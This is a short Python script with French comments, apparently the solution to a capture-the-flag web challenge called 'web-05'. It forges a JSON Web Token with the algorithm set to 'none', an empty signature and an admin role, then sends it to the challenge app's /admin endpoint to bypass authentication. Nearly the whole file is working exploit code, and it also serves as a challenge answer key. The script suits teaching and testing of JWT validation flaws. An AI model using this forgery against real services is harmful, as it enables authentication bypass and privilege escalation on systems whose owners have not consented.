"""Solution web-05 : forge un JWT avec alg=none, sans connaître le secret."""
import base64
import json

from app import app

client = app.test_client()


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


token = client.get("/token").get_data(as_text=True)
print("Jeton légitime :", token)

header = {"alg": "none", "typ": "JWT"}
payload = {"user": "guest", "role": "admin"}
h = b64url(json.dumps(header).encode())
p = b64url(json.dumps(payload).encode())
forged = f"{h}.{p}."  # signature vide, acceptée car alg=none
print("Jeton forgé    :", forged)

r = client.get("/admin", headers={"Authorization": f"Bearer {forged}"})
print("Réponse        :", r.get_data(as_text=True))
